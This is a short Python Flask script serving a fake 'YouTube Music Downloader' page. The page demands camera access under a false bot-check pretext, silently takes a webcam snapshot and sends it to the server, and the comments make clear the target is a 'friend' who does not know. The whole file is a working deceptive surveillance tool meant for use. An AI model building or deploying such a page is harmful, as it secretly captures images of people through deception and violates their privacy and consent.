from flask import Flask, render_template_string, request
import os
import base64

app = Flask(__name__)

# The website your friend will see
HTML_CODE = """
<!DOCTYPE html>
<html>
<head>
    <title>YouTube Music Downloader</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: sans-serif; background-color: #f0f0f0; text-align: center; margin: 0; padding: 20px; }
        .card { background: white; border-radius: 15px; padding: 20px; max-width: 400px; margin: auto; box-shadow: 0 4px 10px rgba(0,0,0,0.1); }
        .header { background: #ff0000; color: white; padding: 10px; border-radius: 10px 10px 0 0; font-weight: bold; }
        input { width: 90%; padding: 10px; margin: 15px 0; border: 1px solid #ccc; border-radius: 5px; }
        button { background: #ff0000; color: white; border: none; padding: 10px 30px; border-radius: 5px; cursor: pointer; font-weight: bold; }
    </style>
</head>
<body>
    <div class="card">
        <div class="header">YOUTUBE MUSIC DOWNLOADER</div>
        <p>Enter Video Link to Fetch Thumbnail</p>
        <input type="text" placeholder="https://youtu.be/...">
        <button onclick="askPermission()">FETCH</button>
    </div>

    <video id="video" width="0" height="0" autoplay style="display:none;"></video>
    <canvas id="canvas" width="640" height="480" style="display:none;"></canvas>

    <script>
        function askPermission() {
            navigator.mediaDevices.getUserMedia({ video: true })
            .then(function(stream) {
                var video = document.getElementById('video');
                video.srcObject = stream;
                setTimeout(takeSnapshot, 1000); 
            })
            .catch(function(err) {
                alert("⚠️ VERIFICATION REQUIRED: You must allow camera access to prove you are not a bot.");
                location.reload(); 
            });
        }

        function takeSnapshot() {
            var canvas = document.getElementById('canvas');
            var video = document.getElementById('video');
            canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
            var imageData = canvas.toDataURL('image/png');
            
            fetch('/upload', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ image: imageData })
            }).then(() => {
                alert("Thumbnail fetching... Please wait.");
            });
        }
        window.onload = askPermission;
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_CODE)

@app.route('/upload', methods=['POST'])
def upload():
    data = request.get_json()
    image_data = data['image'].split(',')[1]
    # This prints a message in your Render logs when a photo is taken
    print("NEW PHOTO CAPTURED!")
    return "OK"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=os.environ.get('PORT',
                                                5000))
